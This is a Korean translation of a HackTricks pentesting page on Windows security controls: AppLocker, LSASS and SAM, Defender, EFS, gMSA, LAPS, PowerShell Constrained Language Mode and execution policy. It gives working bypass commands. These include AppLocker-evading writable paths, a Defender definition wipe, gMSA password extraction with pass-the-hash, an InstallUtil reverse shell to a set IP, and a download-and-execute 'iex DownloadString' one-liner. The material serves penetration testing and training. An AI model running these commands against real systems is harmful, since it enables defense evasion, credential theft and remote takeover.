# <span class="translation-source-anchor" id="windows-security-controls"></span>Windows 보안 제어

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker 정책

애플리케이션 허용 목록은 시스템에 존재하거나 실행되도록 허용된 승인 소프트웨어 애플리케이션 또는 실행 파일의 목록입니다. 이는 조직의 특정 비즈니스 요구 사항에 부합하지 않는 유해한 맬웨어와 승인되지 않은 소프트웨어로부터 환경을 보호하는 것을 목표로 합니다.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker)는 Microsoft의 **애플리케이션 허용 목록 솔루션**으로, 시스템 관리자가 사용자가 실행할 수 있는 **애플리케이션과 파일을** 제어할 수 있게 해 줍니다. 실행 파일, 스크립트, Windows 설치 관리자 파일, DLL, 패키지 앱 및 패키지 앱 설치 관리자에 대해 **세밀하게 제어**할 수 있습니다.\
조직에서는 흔히 **cmd.exe와 PowerShell.exe를 차단**하고 특정 디렉터리에 대한 쓰기 액세스를 제한하지만, **이 모든 조치를 우회할 수 있습니다**.

### <span class="translation-source-anchor" id="check"></span>확인

차단 목록/허용 목록에 있는 파일 및 확장자를 확인합니다:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

이 레지스트리 경로에는 AppLocker가 적용한 구성과 정책이 포함되어 있어 시스템에 현재 적용 중인 규칙 집합을 검토할 수 있습니다:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>우회

- AppLocker 정책을 우회하는 데 유용한 **쓰기 가능한 폴더** : AppLocker에서 `C:\Windows\System32` 또는 `C:\Windows` 아래의 파일 실행을 허용한다면, 이를 **우회하는 데** 사용할 수 있는 **쓰기 가능한 폴더**가 있습니다.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- 일반적으로 **신뢰할 수 있는** [**"LOLBAS"**](https://lolbas-project.github.io/) 바이너리도 AppLocker를 우회하는 데 유용할 수 있습니다.
- **허술하게 작성된 규칙도 우회될 수 있습니다**
  - 예를 들어 **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, 어디든 **`allowed`라는 폴더를 만들면** 허용됩니다.
  - 조직에서는 흔히 **`%System32%\WindowsPowerShell\v1.0\powershell.exe` 실행 파일을 차단하는 데** 집중하지만, **다른** [**PowerShell 실행 파일 위치**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), 예를 들어 `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` 또는 `PowerShell_ISE.exe`는 간과합니다.
- 시스템에 추가 부하를 주고 아무것도 손상되지 않도록 충분히 테스트해야 하므로 **DLL 적용이 활성화된 경우는 매우 드뭅니다** . 따라서 **DLL을 백도어로 사용하면 AppLocker를 우회하는 데 도움이 됩니다**.
- [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) 또는 [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick)을 사용하여 모든 프로세스에서 **Powershell** 코드를 실행하고 AppLocker를 우회할 수 있습니다. 자세한 내용은 확인하세요: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>자격 증명 저장소

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>보안 계정 관리자(SAM)

로컬 자격 증명은 이 파일에 있으며, 암호는 해시되어 있습니다.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>로컬 보안 기관(LSA) - LSASS

이 하위 시스템의 **메모리**에는 싱글 사인온을 위해 **자격 증명** (해시됨)이 **저장**됩니다.\
**LSA**는 로컬 **보안 정책** (암호 정책, 사용자 권한 등), **인증**, **액세스 토큰** 등을 관리합니다.\
로컬 로그인의 경우 LSA가 제공된 자격 증명을 **SAM** 파일에서 **확인**하고, 도메인 사용자를 인증하기 위해 **도메인 컨트롤러**와 **통신**합니다.

**LSASS 프로세스**에는 **자격 증명**이 **저장**됩니다. Kerberos 티켓, NT 및 LM 해시, 쉽게 복호화할 수 있는 암호 등이 있습니다.

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSA 비밀 정보

LSA는 일부 자격 증명을 디스크에 저장할 수 있습니다:

- Active Directory 컴퓨터 계정의 암호(도메인 컨트롤러에 연결할 수 없는 경우).
- Windows 서비스 계정의 암호
- 예약된 작업의 암호
- 기타(IIS 애플리케이션 암호 등)

### NTDS.dit

Active Directory 데이터베이스입니다. 도메인 컨트롤러에만 존재합니다.

## <span class="translation-source-anchor" id="defender"></span>디펜더

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender)는 Windows 10 및 Windows 11과 일부 Windows Server 버전에서 사용할 수 있는 바이러스 백신입니다. **`WinPEAS`** 와 같은 일반적인 침투 테스트 도구를 **차단**합니다. 하지만 이러한 보호 기능을 **우회하는 방법**도 있습니다.

### <span class="translation-source-anchor" id="check-1"></span>확인

**Defender**의 **상태**를 확인하려면 PS cmdlet **`Get-MpComputerStatus`** 를 실행하면 됩니다(활성화 여부를 확인하려면 **`RealTimeProtectionEnabled`** 값을 확인하세요):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

항목을 열거하려면 다음 명령도 실행할 수 있습니다:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>암호화 파일 시스템(EFS)

EFS는 **대칭 키**를 사용해 파일을 암호화합니다. 이 키는 **파일 암호화 키(FEK)** 라고 합니다. 이 키는 사용자의 **공개 키**로 암호화되어 암호화된 파일의 $EFS **대체 데이터 스트림**에 저장됩니다. 복호화가 필요한 경우, 사용자의 디지털 인증서에 해당하는 **개인 키**를 사용해 $EFS 스트림에서 FEK를 복호화합니다. 자세한 내용은 [여기](https://en.wikipedia.org/wiki/Encrypting_File_System)에서 확인할 수 있습니다.

사용자가 직접 시작하지 않아도 발생하는 **복호화 시나리오**는 다음과 같습니다.

- 파일이나 폴더를 [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table)와 같은 비 EFS 파일 시스템으로 이동하면 자동으로 복호화됩니다.
- SMB/CIFS 프로토콜을 통해 네트워크로 전송되는 암호화 파일은 전송 전에 복호화됩니다.

이 암호화 방식은 소유자가 암호화된 파일에 **투명하게 액세스**할 수 있게 합니다. 하지만 소유자의 비밀번호를 변경하고 로그인하는 것만으로는 복호화할 수 없습니다.

**핵심 요점**:

- EFS는 사용자의 공개 키로 암호화된 대칭 FEK를 사용합니다.
- 복호화할 때는 사용자의 개인 키를 사용해 FEK에 액세스합니다.
- FAT32로 복사하거나 네트워크를 통해 전송하는 등 특정 조건에서는 자동으로 복호화됩니다.
- 암호화된 파일은 추가 조치 없이 소유자가 액세스할 수 있습니다.

### <span class="translation-source-anchor" id="check-efs-info"></span>EFS 정보 확인

다음 경로가 존재하는지 확인하여 **사용자**가 이 **서비스를** **사용했는지** 확인합니다:`C:\users\<username>\appdata\roaming\Microsoft\Protect`

cipher /c \<file>를 사용하여 파일에 **액세스할 수 있는** **사용자**를 확인합니다.\
폴더에서 `cipher /e`와 `cipher /d`를 사용하여 모든 파일을 **암호화**하거나 **복호화**할 수도 있습니다.

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>EFS 파일 복호화

#### <span class="translation-source-anchor" id="being-authority-system"></span>권한 있는 시스템 되기

이 방법을 사용하려면 **피해 사용자**가 호스트 내에서 **프로세스를** **실행 중이어야** 합니다. 그렇다면 `meterpreter` 세션을 사용해 해당 사용자 프로세스의 토큰을 가장할 수 있습니다(`incognito`의 `impersonate_token`). 또는 해당 사용자의 프로세스로 `migrate`할 수도 있습니다.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>사용자의 비밀번호를 아는 경우

Mimikatz 문서에서는 비밀번호를 알고 있을 때 사용자의 인증서 및 개인 키 자료를 가져와 EFS로 보호된 파일을 복호화하는 방법을 설명합니다.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>그룹 관리 서비스 계정(gMSA)

Microsoft는 IT 인프라에서 서비스 계정 관리를 간소화하기 위해 **그룹 관리 서비스 계정(gMSA)** 을 개발했습니다. "**암호 사용 기간 제한 없음**" 설정이 활성화되어 있는 경우가 많은 기존 서비스 계정과 달리, gMSA는 더 안전하고 관리하기 쉬운 솔루션을 제공합니다:

- **자동 암호 관리**: gMSA는 도메인 또는 컴퓨터 정책에 따라 자동으로 변경되는 복잡한 240자 암호를 사용합니다. 이 과정은 Microsoft의 키 배포 서비스(KDC)가 처리하므로 암호를 수동으로 업데이트할 필요가 없습니다.
- **강화된 보안**: 이 계정은 잠금 상태가 되지 않으며 대화형 로그인에 사용할 수 없어 보안이 강화됩니다.
- **여러 호스트 지원**: gMSA는 여러 호스트에서 공유할 수 있으므로 여러 서버에서 실행되는 서비스에 적합합니다.
- **예약된 작업 지원**: 관리 서비스 계정과 달리 gMSA는 예약된 작업 실행을 지원합니다.
- **간소화된 SPN 관리**: 컴퓨터의 sAMaccount 정보나 DNS 이름이 변경되면 시스템이 서비스 사용자 이름(SPN)을 자동으로 업데이트하여 SPN 관리를 간소화합니다.

gMSA의 암호는 LDAP 속성 _**msDS-ManagedPassword**_ 에 저장되며 도메인 컨트롤러(DC)가 30일마다 자동으로 재설정합니다. 이 암호는 [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)이라고 하는 암호화된 데이터 블롭으로, 권한이 있는 관리자와 gMSA가 설치된 서버만 검색할 수 있어 안전한 환경을 보장합니다. 이 정보에 액세스하려면 LDAPS와 같은 보안 연결을 사용하거나 'Sealing & Secure'로 연결을 인증해야 합니다.

![gMSA 암호를 검색하기 위해 NTLM 인증 릴레이](../../images/asd1.png)<sup>[[1]](#references)</sup>

[**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)를 사용해 이 암호를 읽을 수 있습니다:<sup>[[2]](#references)</sup>

```
/GMSAPasswordReader --AccountName jkohler
```

[**보관된 원본 연구에서 자세히 알아보기**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/).<sup>[[1]](#references)</sup>

같은 연구에서는 릴레이된 주체에 `msDS-ManagedPassword`를 읽을 권한이 있을 때 **NTLM 릴레이 공격**으로 **gMSA 암호**를 획득하는 방법을 설명합니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>ACL 체이닝을 악용해 gMSA 관리 암호 읽기(GenericAll -> ReadGMSAPassword)

많은 환경에서 권한이 낮은 사용자는 잘못 구성된 개체 ACL을 악용해 DC를 침해하지 않고도 gMSA 비밀에 접근할 수 있습니다:<sup>[[3]](#references)</sup>

- 제어할 수 있는 그룹(예: GenericAll/GenericWrite를 통해)에 gMSA에 대한 `ReadGMSAPassword` 권한이 부여되어 있습니다.
- 해당 그룹에 자신을 추가하면 LDAP를 통해 gMSA의 `msDS-ManagedPassword` 블롭을 읽을 권한을 얻게 되며, 이를 통해 사용할 수 있는 NTLM 자격 증명을 도출할 수 있습니다.

일반적인 작업 흐름:

1) BloodHound로 경로를 찾고 발판이 된 주체를 Owned로 표시하세요. 다음과 같은 엣지를 찾아보세요:
   - GroupA 모든 권한 -> GroupB; GroupB gMSA 암호 읽기 -> gMSA

2) 제어할 수 있는 중간 그룹에 자신을 추가합니다(bloodyAD 사용 예):

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) LDAP를 통해 gMSA 관리 암호를 읽고 NTLM 해시를 도출합니다. NetExec은 `msDS-ManagedPassword` 추출과 NTLM 변환을 자동화합니다:

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) NTLM 해시를 사용해 gMSA로 인증합니다(평문은 필요하지 않음). 계정이 Remote Management Users 그룹에 속해 있으면 WinRM을 바로 사용할 수 있습니다:

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- `msDS-ManagedPassword`를 LDAP로 읽으려면 봉인(sealing)이 필요합니다(예: LDAPS/sign+seal). 도구가 이 과정을 자동으로 처리합니다.
- gMSA에는 WinRM과 같은 로컬 권한이 부여되는 경우가 많습니다. 측면 이동을 계획할 때 그룹 멤버십(예: Remote Management Users)을 확인하세요.
- 직접 NTLM을 계산하기 위해 블롭만 필요한 경우 MSDS-MANAGEDPASSWORD_BLOB 구조를 참조하세요.

또 다른 ACL 경로는 gMSA 개체 자체에 대한 쓰기 권한입니다. `msDS-GroupMSAMembership`는 어떤 주체가 관리 암호를 검색할 수 있는지 결정하는 데 사용되는 보안 설명자입니다. 스키마 GUID는 `888eedd6-ce04-df40-b462-b8a50e41ba38`입니다. 사용자가 제어하는 그룹에 해당 특성에 대한 정확한 `WriteProperty` ACE가 있으면 리더 목록을 변경할 후보 경로가 될 수 있습니다. 이는 이미 리더로 등록되어 있는 것과는 다릅니다. 이 경로를 사용할 수 있다고 판단하기 전에 전체 DACL, 거부 및 상속된 ACE, 유효 권한을 확인하세요. 새 그룹 멤버십이 적용된 후 암호를 읽으려면 토큰/세션도 새로 고쳐야 합니다.<sup>[[7]](#references)</sup>



## LAPS

**로컬 관리자 암호 솔루션(LAPS)** 은 [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899)에서 다운로드할 수 있으며, 로컬 관리자 암호를 관리할 수 있게 해줍니다. 이 암호는 **무작위로 생성되고** 서로 다르며 **정기적으로 변경**되고, Active Directory에 중앙 저장됩니다. 이 암호에 대한 액세스는 ACL을 통해 권한이 부여된 사용자로 제한됩니다. 충분한 권한이 부여되면 로컬 관리자 암호를 읽을 수 있습니다.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>PS 제한된 언어 모드

PowerShell [**제한된 언어 모드**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/)는 COM 개체 차단, 승인된 .NET 형식만 허용, XAML 기반 워크플로 및 PowerShell 클래스 차단 등을 통해 PowerShell을 효과적으로 사용하는 데 필요한 여러 기능을 **제한합니다** .

### <span class="translation-source-anchor" id="check-2"></span>**확인**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>우회

```bash
#Easy bypass
Powershell -version 2
```

현재 Windows 버전에서는 해당 우회 방법이 더 이상 작동하지 않지만, [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM)을 사용할 수 있습니다.\
컴파일하려면 **다음이 필요할 수 있습니다** . **** _**참조 추가**_ -> _찾아보기_ ->_찾아보기_ -> 추가 `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` 그리고 **프로젝트를 .Net4.5로 변경**하세요.

#### <span class="translation-source-anchor" id="direct-bypass"></span>직접 우회:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>리버스 셸:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

[**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) 또는 [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick)을 사용해 모든 프로세스에서 **PowerShell** 코드를 실행하고 제한된 모드를 우회할 수 있습니다. 자세한 내용은 확인하세요: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>PS 실행 정책

기본적으로 **제한됨**으로 설정되어 있습니다. 이 정책을 우회하는 주요 방법:

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

자세한 내용은 [여기](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)에서 확인할 수 있습니다<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>보안 지원 공급자 인터페이스(SSPI)

사용자를 인증하는 데 사용할 수 있는 API입니다.

SSPI는 통신하는 두 컴퓨터에 적절한 인증 프로토콜을 선택하며, 사용 가능한 경우 Kerberos를 우선합니다. 이러한 프로토콜은 Windows에서 DLL로 설치되는 보안 지원 공급자(SSP)가 구현하며, 협상된 공급자를 양쪽 피어가 모두 지원해야 합니다.

### <span class="translation-source-anchor" id="main-ssps"></span>주요 SSP

- **Kerberos**: 권장 방식
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** 및 **NTLMv2**: 호환성 문제
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: 웹 서버 및 LDAP에서 사용하며, 비밀번호는 MD5 해시 형식으로 저장됩니다
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL 및 TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: 사용할 프로토콜을 협상하는 데 사용됩니다(Kerberos 또는 NTLM 중 선택하며, 기본값은 Kerberos입니다)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>협상 과정에서 여러 방법 또는 하나의 방법만 제시될 수 있습니다.

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - 사용자 계정 컨트롤

[사용자 계정 컨트롤(UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works)은 **권한 상승 작업에 대한 동의 프롬프트**를 표시하는 기능입니다.


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [gMSA 릴레이 – cube0x0 (인터넷 아카이브)](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf: 권한 체이닝을 통한 WinRM gMSA](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – AppLocker 및 PowerShell 제한된 언어 모드 우회](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – PowerShell 실행 정책을 우회하는 15가지 방법](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [howto ~ EFS 파일 복호화](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft - ms-DS-GroupMSAMembership 특성](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
